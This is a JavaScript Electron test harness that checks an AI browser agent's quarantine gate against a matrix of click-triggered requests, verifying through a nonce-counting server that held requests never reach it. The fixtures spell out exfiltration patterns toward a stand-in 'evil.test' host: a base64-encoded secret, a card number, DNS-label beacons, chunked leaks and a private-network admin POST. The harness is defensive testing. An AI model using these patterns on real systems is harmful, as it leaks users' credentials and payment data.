'use strict'
// SPDX-License-Identifier: AGPL-3.0-only
// WP-D Phase 3: the whole WP-D fixture matrix end to end in REAL Electron: a real page clicks a real button, WP-A's REAL trial host (the request
// pipeline hold, quarantine-trial.cjs through the real browser-host.cjs) parks every request, WP-D's REAL quarantine gate (the bundled
// agent-core.cjs: normalizeTrial -> rules F7-F9 / B5-B8 / A7 / A8 -> investigators on typed facts only -> clearance bound to digest + trialId) decides on the
// host's REAL TrialRawFacts, and the decision is applied exactly as WP-C's TrialRunner does (consume the trial clearance, release the original held
// requests once, or drop). "Pass" is always a measured server-hit count for one nonce on a nonce-counting server, never a log line.
// NOT covered here (and said so): the dispatcher / TrialRunner plumbing (WP-C's trial-dispatcher tests and the real-dispatcher run own that), a real
// model (investigators are scripted), WP-B storage revert on drop beyond what a case touches.
//
// Run (fresh data folder, never the live profile):
//   ACIRA_BROWSER_TEST_DATA=<fresh folder under .scratch/.runtime> \
//   node_modules/electron/dist/electron.exe packages/agent-core/test/quarantine/electron/trial-e2e-harness.cjs [--only=a,b] [--fast]
// *.test is mapped to 127.0.0.1 (host-resolver-rules): site.test = the page, evil.test / other.test = other sites. Exit code 0 = every check passed.
// Prints one TRIAL_E2E_HARNESS_RESULT line. The harness pattern (server, environment, click) follows trial-hold-harness.cjs (WP-A).

const path = require('node:path')
const fs = require('node:fs')
const http = require('node:http')
const crypto = require('node:crypto')
const { app, BrowserWindow, session } = require('electron')

const REPO = path.resolve(__dirname, '../../../../..')
const DESKTOP = path.join(REPO, 'desktop')
const argv = process.argv.slice(2)
const only = (argv.find((a) => a.startsWith('--only=')) || '').slice(7).split(',').filter(Boolean)
const FAST = argv.includes('--fast')

const dataRoot = process.env.ACIRA_BROWSER_TEST_DATA || path.join(REPO, '.scratch', '.runtime', 'trial-e2e-' + process.pid)
fs.mkdirSync(dataRoot, { recursive: true })
process.env.ACIRA_BROWSER_TEST_DATA = dataRoot
app.setPath('userData', path.join(dataRoot, 'userData'))
app.commandLine.appendSwitch('host-resolver-rules', 'MAP *.test 127.0.0.1')
app.commandLine.appendSwitch('blink-settings', 'dnsPrefetchingEnabled=false')
app.commandLine.appendSwitch('disable-features', 'HttpsUpgrades')
app.on('window-all-closed', () => {})

const { RequestPipeline } = require(path.join(DESKTOP, 'request-pipeline.cjs'))
const { createBrowserHost } = require(path.join(DESKTOP, 'agent', 'browser-host.cjs'))
const { createTrialHost } = require(path.join(DESKTOP, 'agent', 'quarantine-trial.cjs'))
const pageDebugger = require(path.join(DESKTOP, 'page-debugger.cjs'))
const { createPopupGate } = require(path.join(DESKTOP, 'popup-gate.cjs'))
const core = require(path.join(DESKTOP, 'agent', 'agent-core.cjs'))

const sleep = (ms) => new Promise((r) => setTimeout(r, ms))
const now = () => Date.now()
async function until(pred, ms = 3000, step = 25) { const end = now() + ms; while (now() < end) { if (await pred()) return true; await sleep(step) } return !!(await pred()) }
const results = []
const infos = []
const check = (name, ok, detail) => { results.push({ name, ok: !!ok, ...(ok ? {} : { detail: String(detail === undefined ? '' : typeof detail === 'string' ? detail : JSON.stringify(detail)).slice(0, 600) }) }); console.log(`${ok ? 'PASS' : 'FAIL'} ${name}${ok ? '' : ' :: ' + String(detail === undefined ? '' : typeof detail === 'string' ? detail : JSON.stringify(detail)).slice(0, 400)}`) }
const info = (name, value) => { infos.push({ name, value }); console.log(`INFO ${name} = ${typeof value === 'string' ? value : JSON.stringify(value)}`) }
const uid = (p) => p + '-' + crypto.randomBytes(4).toString('hex')

// ---- the fixture matrix (one button page per WP-D row of the design report) ------------------------------------------------------------------
const SECRET = 'hunter2-S3cret!pw-vault'
const TAINT_TEXT = 'Quarterly salary review for the whole finance team is attached'
const B64 = (s) => Buffer.from(s, 'utf8').toString('base64url')
const KEEP = ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm', 'n', 'o', 'p', 'q', 'r', 's', 't', 'u', 'v', 'w', 'x', 'y', 'z', '0', '1', '2', '3', '4', '5', '6', '7', '8', '9', 'A', 'B', 'C', 'D']
// js runs on click; {{S}} = http://site.test:PORT (the page's site), {{E}} = evil.test, {{O}} = other.test, {{PORT}}, N = the case nonce
const MATRIX = {
  showmore_payment: { control: 'Show more', nameClass: 'benign', js: `fetch('{{S}}/v1/payment_intents/pi_3NxYz/confirm?n='+N,{method:'POST',mode:'no-cors',body:'payment_method=pm_1'})`, expect: { outcome: 'block', rule: 'B6' }, hits: 'one:0', noModels: true },
  gql_get_mutation: { control: '', nameClass: 'unnamed', js: `fetch('{{S}}/graphql?query='+encodeURIComponent('mutation sendMessage($t:ID!){sendMessage(to:$t,body:"hi"){id}}')+'&operationName=sendMessage&n='+N,{mode:'no-cors'})`, expect: { outcome: 'block', rule: 'B5' }, hits: 'one:0', noModels: true },
  gql_persisted_only: { control: '', nameClass: 'unnamed', js: `fetch('{{S}}/graphql?n='+N,{method:'POST',mode:'no-cors',body:JSON.stringify({operationName:'Op',extensions:{persistedQuery:{version:1,sha256Hash:'ecf4edb46db40b5132295c0291d62fb65d6759a9eedfa4d5d612dd5ec54a6b38'}}})})`, expect: { outcome: 'ask_user', rule: 'B7' }, investigators: 'benign', hits: 'one:0' },
  vault_secret_b64: { control: '', nameClass: 'unnamed', secrets: [SECRET], js: `fetch('{{E}}/p?d=${B64(SECRET)}&n='+N,{mode:'no-cors'})`, expect: { outcome: 'block', rule: 'F7', locked: true }, hits: 'one:0', noModels: true },
  cross_profile_taint: { control: '', nameClass: 'unnamed', reads: [[TAINT_TEXT, 'https://bank.example', 'p2']], js: `fetch('{{E}}/log?n='+N,{method:'POST',mode:'no-cors',body:'notes=${TAINT_TEXT}'})`, expect: { outcome: 'block', rule: 'F7', locked: true }, hits: 'one:0', noModels: true },
  luhn_card: { control: 'Continue', nameClass: 'submit', js: `fetch('{{E}}/c?n='+N,{method:'POST',mode:'no-cors',body:'cc=4242 4242 4242 4242&exp=12/29'})`, expect: { outcome: 'block', rule: 'B5' }, hits: 'one:0', noModels: true },
  private_net: { control: '', nameClass: 'unnamed', js: `fetch('http://10.0.0.5/admin/reset?n='+N,{method:'POST',mode:'no-cors',body:'x=1'}).catch(()=>{})`, expect: { outcome: 'block', rule: 'F8', locked: true }, hits: 'none', noModels: true },
  dns_hex_label: { control: '', nameClass: 'unnamed', js: `new Image().src='http://6a7d3f9e0b1c2d4e5f60718293a4b5c6.evil.test:{{PORT}}/p.gif?n='+N`, expect: { outcome: 'block', rule: 'B5' }, hits: 'one:0', noModels: true },
  chunking_40: { control: '', nameClass: 'unnamed', js: `for(let i=0;i<40;i++){fetch('{{E}}/p?i='+i+'&c='+${JSON.stringify(KEEP)}[i]+'&n='+N+'-'+i,{method:'POST',mode:'no-cors',body:''})}`, expect: { outcome: 'block', rule: 'B5' }, hits: 'prefix:0', noModels: true },
  inert_click: { control: '', nameClass: 'unnamed', js: `document.title='clicked'`, expect: { outcome: 'allow', rule: 'A7' }, hits: 'none', noModels: true },
  same_site_get: { control: 'More', nameClass: 'benign', js: `fetch('{{S}}/api/items?page=2&n='+N,{mode:'no-cors'})`, expect: { outcome: 'allow', rule: 'A7' }, hits: 'one:1', noModels: true },
  low_impact_write: { control: '', nameClass: 'unnamed', js: `fetch('{{S}}/api/preferences?n='+N,{method:'POST',mode:'no-cors',body:JSON.stringify({density:'compact'})})`, expect: { outcome: 'allow', rule: 'A8' }, investigators: 'benign', hits: 'one:1' },
  tracker_dropped: { control: 'More', nameClass: 'benign', js: `fetch('{{S}}/api/items?page=2&n='+N,{mode:'no-cors'});fetch('http://www.google-analytics.com/g/collect?v=2&tid=G-ABC123',{method:'POST',mode:'no-cors',body:'en=click'})`, expect: { outcome: 'allow', rule: 'A7' }, hits: 'one:1', noModels: true, expectDropped: 1, trackerMatcher: true },
  coverage_preexisting_ws: { control: 'More', nameClass: 'benign', preexistingWs: true, js: `fetch('{{S}}/api/items?page=2&n='+N,{mode:'no-cors'})`, expect: { outcome: 'ask_user', rule: 'F9' }, hits: 'one:0', noModels: true },
}

// ---- nonce-counting server --------------------------------------------------------------------------------------------------------------------------
const GUID = '258EAFA5-E914-47DA-95CA-C5AB0DC85B11'
function startServer() {
  const entries = []
  let port = 0
  const sub = (t) => t.replace(/\{\{PORT\}\}/g, String(port)).replace(/\{\{S\}\}/g, `http://site.test:${port}`).replace(/\{\{E\}\}/g, `http://evil.test:${port}`).replace(/\{\{O\}\}/g, `http://other.test:${port}`).replace(/\{\{WS_E\}\}/g, `ws://evil.test:${port}`)
  const srv = http.createServer((req, res) => {
    const u = new URL(req.url, 'http://x'), chunks = []
    req.on('data', (c) => chunks.push(c))
    req.on('end', () => {
      const body = Buffer.concat(chunks)
      const n = u.searchParams.get('n') || ''
      const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': 'GET,POST,PUT,OPTIONS' }
      entries.push({ t: now(), kind: req.method === 'OPTIONS' ? 'preflight' : 'http', host: (req.headers.host || '').split(':')[0], method: req.method, path: u.pathname, n, len: body.length })
      if (req.method === 'OPTIONS') { res.writeHead(204, cors); return res.end() }
      const m = /^\/page\/([\w-]+)$/.exec(u.pathname)
      if (m && MATRIX[m[1]]) {
        const c = MATRIX[m[1]]
        const html = `<html><head><title>case</title></head><body><button id="go" style="position:fixed;left:40px;top:40px;width:200px;height:60px">${c.control || '&#9881;'}</button>
<script>const N=new URLSearchParams(location.search).get('n');${c.preexistingWs ? `window.__ws=new WebSocket('{{WS_E}}/ws?n='+N+'-ws');` : ''}document.getElementById('go').addEventListener('click',()=>{ ${c.js} })</script></body></html>`
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' })
        return res.end(sub(html))
      }
      res.writeHead(200, { ...cors, 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' })
      res.end('<html><body>ok</body></html>')
    })
  })
  srv.on('upgrade', (req, socket) => {
    const u = new URL(req.url, 'http://x')
    entries.push({ t: now(), kind: 'ws-upgrade', host: (req.headers.host || '').split(':')[0], path: u.pathname, n: u.searchParams.get('n') || '' })
    const accept = crypto.createHash('sha1').update(req.headers['sec-websocket-key'] + GUID).digest('base64')
    socket.write(`HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${accept}\r\n\r\n`)
    socket.on('error', () => {})
  })
  const api = {
    entries,
    hits: (n) => entries.filter((e) => e.kind === 'http' && e.n === n && !e.path.startsWith('/page/')).length,
    hitsPrefix: (p) => entries.filter((e) => e.kind === 'http' && e.n.startsWith(p) && !e.path.startsWith('/page/')).length,
    get port() { return port },
    close: () => { srv.closeAllConnections?.(); srv.close() },
  }
  return new Promise((resolve) => srv.listen(0, '127.0.0.1', () => { port = srv.address().port; resolve(api) }))
}

// ---- environment ---------------------------------------------------------------------------------------------------------------------------------
let partSeq = 0
function makeEnv(server, name) {
  const partition = `trial-e2e-${++partSeq}-${name}`
  const ses = session.fromPartition(partition)
  const pipeline = new RequestPipeline(ses)
  const anchor = new BrowserWindow({ show: false, width: 300, height: 200 })
  const env = { name, partition, ses, pipeline, anchor, server, tabs: new Map(), pages: new Map(), state: { tabs: [], browserProfiles: [{ id: 'p1', name: 'P' }], activeTabId: null, settings: {}, activeBrowserProfileId: 'p1' }, runId: uid('run'), asked: [] }
  env.popupGate = createPopupGate()
  env.trial = createTrialHost({ electron: require('electron'), log: () => {}, defaults: { dnsHeader: true } })
  env.trial.sentinel.setResolver((i) => { env.asked.push(i); return 'drop' })
  const adapter = { window: () => anchor, state: () => env.state, pages: () => env.pages, pageDebugger, capture: () => null, restricted: () => false, pipeline: () => pipeline, dispatch: () => {} }
  env.host = createBrowserHost({ electron: require('electron'), pageDebugger, log: () => {}, trial: env.trial })
  env.host.addWindow(adapter)
  env.host.onPageNavigation(() => true)
  ses.setPermissionCheckHandler(() => false)
  return env
}
async function openTab(env, url, { claim = true } = {}) {
  const id = uid('tab')
  const win = new BrowserWindow({ show: false, width: 900, height: 700, webPreferences: { partition: env.partition, sandbox: true, contextIsolation: true } })
  const wc = win.webContents
  const tab = { id, win, wc, cdp: null }
  env.tabs.set(id, tab)
  env.state.tabs.push({ id, browserProfileId: 'p1', contentKind: 'web', url: '', title: '' })
  env.pages.set(id, { view: { webContents: wc } })
  env.popupGate.attach(wc)
  wc.setWindowOpenHandler(() => ({ action: 'deny' }))
  await wc.loadURL('about:blank')
  if (!claim) { await wc.loadURL(url); return tab }
  await env.host.prepareAgentTab(id, env.runId)
  tab.cdp = await env.host.acquireCdp(id, 'acira-agent')
  await wc.loadURL(url)
  return tab
}
async function claimTab(env, tab) {
  await env.host.prepareAgentTab(tab.id, env.runId)
  tab.cdp = await env.host.acquireCdp(tab.id, 'acira-agent')
}
async function closeEnv(env) {
  try { env.trial.abortRun(env.runId, 'cleanup') } catch { /* ignore */ }
  for (const t of [...env.tabs.values()]) { try { t.cdp && t.cdp.release() } catch { /* gone */ } try { await env.host.releaseAgentTab(t.id) } catch { /* gone */ } try { t.win.destroy() } catch { /* gone */ } }
  try { env.anchor.destroy() } catch { /* gone */ }
  try { env.host.dispose() } catch { /* ignore */ }
  try { env.trial.dispose() } catch { /* ignore */ }
}
const withTimeout = (p, ms, label) => Promise.race([p, new Promise((_, rej) => setTimeout(() => rej(new Error(label + ' timed out ' + ms)), ms).unref?.())])
const ev = (tab, expr) => withTimeout(tab.wc.mainFrame.executeJavaScript(expr, false), 8000, 'executeJavaScript')
async function click(tab, selector = '#go') {
  const r = await ev(tab, `(()=>{const e=document.querySelector(${JSON.stringify(selector)});if(!e)return null;if(window.__cs===undefined){window.__cs=0;document.addEventListener('click',()=>{window.__cs++},true)}const b=e.getBoundingClientRect();return{x:b.x+b.width/2,y:b.y+b.height/2,seen:window.__cs}})()`)
  if (!r) throw new Error('no element ' + selector)
  const send = (type, extra) => tab.cdp.send('Input.dispatchMouseEvent', { type, x: r.x, y: r.y, button: 'left', clickCount: 1, ...extra })
  for (let attempt = 0; attempt < 3; attempt++) {
    await tab.cdp.send('Input.dispatchMouseEvent', { type: 'mouseMoved', x: r.x, y: r.y })
    await send('mousePressed'); await send('mouseReleased')
    const delivered = await until(async () => { try { return (await withTimeout(ev(tab, 'window.__cs'), 250, 'read')) > r.seen } catch { return true } }, 700, 50)
    if (delivered) return
  }
}

// ---- WP-D side: the real gate with scripted investigators --------------------------------------------------------------------------------------------
function investigators(kind) {
  const base = { v: 1, action_class: 'select', destination_kind: 'same_origin', form_destination_matches_page: 'not_a_form', data_leaving: ['none'], cross_context_flow: 'none', recipient_provenance: 'not_applicable', amount_provenance: 'not_applicable', money_amount_minor: null, currency: null, reversibility: 'reversible', injection_indicators: ['none'], matches_user_intent: 'yes', confidence: 92 }
  return async (req) => {
    calls.push(req)
    if (kind === 'fail') return { ok: false, reason: 'unavailable', code: 'model_error' }
    return { ok: true, value: base }
  }
}
let calls = []
const dfactsOf = (nameClass) => ({
  tab_profile_id: 'p1', home_profile_id: 'p1', target_role: 'button', target_name_class: nameClass, d_action_class: 'unknown', is_new_origin: false, in_task_scope: true,
  form_destination_matches_page: null, has_password_field: false, has_card_field: false, has_otp_field: false, recipient_in_user_msg: null, amount_in_user_msg: null,
  typed_value_in_user_msg: null, d_amount_minor: null, d_currency: null, taint_hit: false, tripwire_hits: 0, hidden_text_hits: 0, download_class: 'none', upload_path_class: 'none',
  grant_ok: true, flow_granted: false, wrong_account: false, private_or_secured_tab: false, probe: null,
})
const envelopeOf = (facts, trialId, digest, exclude = new Set()) => {
  const held = facts.requests.filter((r) => r.state === 'held' && !exclude.has(String(r.id)))
  return { trialId, digest, requests: held.map((r) => ({ method: r.method, url: r.url, resourceType: r.resourceType, ...(r.body ? { bodySha256: r.body.sha256 } : {}) })), destSites: [...new Set(held.map((r) => { try { return new URL(r.url).hostname.split('.').slice(-2).join('.') } catch { return '' } }))], hash: 'h' }
}

async function runCase(name, server) {
  const c = MATRIX[name]
  const env = makeEnv(server, name)
  const N = uid('n')
  const guard = core.createContentGuard()
  for (const s of c.secrets || []) guard.registerSecret(env.runId, s)
  for (const [text, origin, profile] of c.reads || []) guard.recordRead(env.runId, text, origin, profile)
  calls = []
  const events = []
  const gate = core.createQuarantineGate({ guard, structured: investigators(c.investigators || 'fail'), emit: (e) => events.push(e) })
  try {
    let tab
    const url = `http://site.test:${server.port}/page/${name}?n=${N}`
    if (c.preexistingWs) {
      tab = await openTab(env, url, { claim: false })
      await sleep(600) // the socket handshake completes before the tab is claimed: the shell cannot see its frames
      await claimTab(env, tab)
    } else {
      tab = await openTab(env, url)
    }
    const trialId = uid('trial'), digest = 'digest-' + trialId
    const ac = new AbortController()
    const h = await env.trial.begin(tab.id, { runId: env.runId, epoch: 1, trialId, signal: ac.signal, digest })
    h.mark?.('click')
    await click(tab)
    await h.settle({ quietMs: 500, minMs: 900, capMs: 3500 })
    const raw = await h.facts()
    info(`${name}: coverage`, raw.coverage); info(`${name}: window`, raw.window)
    info(`${name}: held requests`, raw.requests.map((r) => `${r.method} ${r.url.replace(/\?.*$/, '')} [${r.state}]`).slice(0, 6))
    const before = c.hits === 'prefix:0' ? server.hitsPrefix(N) : server.hits(N)
    check(`${name}: nothing reached the server while held`, before === 0, before)
    const ctx = {
      runId: env.runId, workerId: 'w1', digest, trialId,
      facts: { tool: 'click', kind: 'click', effect: 'write', tabId: tab.id, profileId: 'p1', url, origin: `http://site.test:${server.port}` },
      verdict: { decision: 'ask', tier: 3, actionClass: 'unknown', ruleIds: [], reasonTpl: 'x', locked: false, fromUnknownOnly: true }, posture: 'ask_first', suspicious: false, userMessages: ['Look at my cart'],
    }
    const decision = await gate.resolveTrial({ tool: 'click', args: {} }, dfactsOf(c.nameClass), raw, ctx, ac.signal)
    info(`${name}: decision`, { outcome: decision.outcome, ruleIds: decision.ruleIds, held: (decision.heldEffects || []).length, models: calls.length })
    check(`${name}: outcome ${c.expect.outcome}`, decision.outcome === c.expect.outcome, decision.outcome + ' via ' + decision.ruleIds.join(','))
    check(`${name}: rule ${c.expect.rule}`, decision.ruleIds.includes(c.expect.rule), decision.ruleIds)
    if (c.noModels) check(`${name}: decided without any investigator call`, calls.length === 0, calls.length)
    if (c.expect.locked) check(`${name}: locked floor, no "allow once anyway"`, gate.allowOnce(decision.caseId).code === 'locked', gate.allowOnce(decision.caseId))
    if ((decision.heldEffects || []).length) {
      const lines = core.renderHeldEffects(decision.heldEffects, decision.ruleIds)
      info(`${name}: typed ask payload`, lines)
      check(`${name}: ask payload is typed text only`, lines.every((l) => /held requests? → [a-z0-9.:\[\]-]+, [A-Z]+, [^<>"\n]+, [^,]+(, rule [A-Za-z0-9]+)?$/.test(l)), lines)
    }
    if (decision.outcome === 'allow') {
      const used = gate.consumeClearance(decision.clearanceId, { runId: env.runId, digest, trialId })
      check(`${name}: the trial clearance is consumable with its trialId`, used && used.ok === true, used)
      const again = gate.consumeClearance(decision.clearanceId, { runId: env.runId, digest, trialId })
      check(`${name}: ...and exactly once`, again && again.ok === false, again)
      const dropIds = new Set(decision.dropped ? decision.dropped.requestIds : [])
      const out = h.release(envelopeOf(raw, trialId, digest, dropIds))
      if (c.expectDropped) check(`${name}: ${c.expectDropped} tracker request(s) left out of the envelope, so the host cancelled them (unmatched) and never released them`, dropIds.size === c.expectDropped && (out.unmatched || 0) >= c.expectDropped, { dropped: [...dropIds], out })
      info(`${name}: release`, out)
      await sleep(1500)
      const after = c.hits === 'prefix:0' ? server.hitsPrefix(N) : server.hits(N)
      if (c.hits === 'one:1') check(`${name}: the ORIGINAL request reached the server exactly once after release`, after === 1, after)
      else check(`${name}: nothing to release`, after === 0 && (out.released || 0) === 0, { after, out })
    } else {
      const out = await h.drop('e2e-not-allowed')
      info(`${name}: drop`, out)
      await sleep(1500)
      const after = c.hits === 'prefix:0' ? server.hitsPrefix(N) : server.hits(N)
      check(`${name}: 0 server hits after drop`, after === 0, after)
      check(`${name}: state dropped`, h.state() === 'dropped', h.state())
      const late = after
      lateChecks.push({ name: `${name}: 30 s later`, server, n: N, prefix: c.hits === 'prefix:0', at: now() + 30000, base: late })
    }
    check(`${name}: quarantine.decided carries the rule id`, events.some((e) => e.type === 'quarantine.decided' && e.summary.decision.ruleIds.includes(c.expect.rule)), events.map((e) => e.type))
  } finally { await closeEnv(env) }
}
const lateChecks = []

async function main(server) {
  const names = Object.keys(MATRIX).filter((n) => !only.length || only.some((o) => n === o || n.startsWith(o)))
  console.log(`[harness] electron ${process.versions.electron} chrome ${process.versions.chrome}; server :${server.port}; ${names.length} cases`)
  // R20: the tracker classifier is the browser's OWN filter lists (tracker-matcher.cjs): known ad / analytics hosts match, ordinary and payment APIs do not
  if (!only.length || only.includes('matcher')) {
    const { createTrackerMatcher } = require(path.join(DESKTOP, 'agent', 'tracker-matcher.cjs'))
    const m = createTrackerMatcher({ electron: require('electron'), warm: false })
    check('tracker matcher: the browser\'s shipped filter engine loads', m.load() === true, m.source())
    const page = 'https://www.example-news.com/article'
    for (const [u, t] of [['https://www.google-analytics.com/g/collect?v=2&tid=G-1', 'xhr'], ['https://connect.facebook.net/en_US/fbevents.js', 'script'], ['https://stats.g.doubleclick.net/j/collect', 'ping'], ['https://static.hotjar.com/c/hotjar-1.js', 'script']]) {
      check(`tracker matcher: ${new URL(u).hostname} is a tracker`, !!m.match({ url: u, resourceType: t, pageUrl: page }))
    }
    for (const [u, t] of [['https://api.stripe.com/v1/payment_intents/pi_1/confirm', 'xhr'], ['https://gmail.googleapis.com/gmail/v1/users/me/messages/send', 'xhr'], ['https://slack.com/api/chat.postMessage', 'xhr'], ['https://en.wikipedia.org/w/api.php?action=query', 'xhr'], ['https://www.google-analytics.com/landing', 'mainFrame']]) {
      check(`tracker matcher: ${new URL(u).hostname}${t === 'mainFrame' ? ' (navigation)' : ''} is not a tracker`, !m.match({ url: u, resourceType: t, pageUrl: page }))
    }
  }
  for (const name of names) {
    const t0 = now()
    try { await runCase(name, server) } catch (error) { check(`${name}: threw`, false, String(error && error.stack || error)) }
    console.log(`[case ${name}] ${now() - t0} ms`)
  }
  if (!FAST && lateChecks.length) {
    const last = Math.max(...lateChecks.map((c) => c.at))
    console.log(`[harness] waiting for the 30 s late checks (${Math.max(0, Math.round((last - now()) / 1000))} s left)`)
    await sleep(Math.max(0, last - now()) + 300)
    for (const c of lateChecks) check(c.name + ' (still 0 hits)', (c.prefix ? c.server.hitsPrefix(c.n) : c.server.hits(c.n)) === 0, c.prefix ? c.server.hitsPrefix(c.n) : c.server.hits(c.n))
  }
  server.close()
  const failed = results.filter((r) => !r.ok)
  console.log(`TRIAL_E2E_HARNESS_RESULT ${JSON.stringify({ total: results.length, failed: failed.length, failures: failed, infos })}`)
  app.exit(failed.length === 0 ? 0 : 1)
}

startServer().then((server) => {
  app.commandLine.appendSwitch('unsafely-treat-insecure-origin-as-secure', ['site.test', 'evil.test', 'other.test'].map((h) => `http://${h}:${server.port}`).join(','))
  return app.whenReady().then(() => main(server))
}).catch((e) => {
  console.log(`TRIAL_E2E_HARNESS_RESULT ${JSON.stringify({ total: 0, failed: 1, error: String(e && e.stack || e) })}`)
  app.exit(2)
})
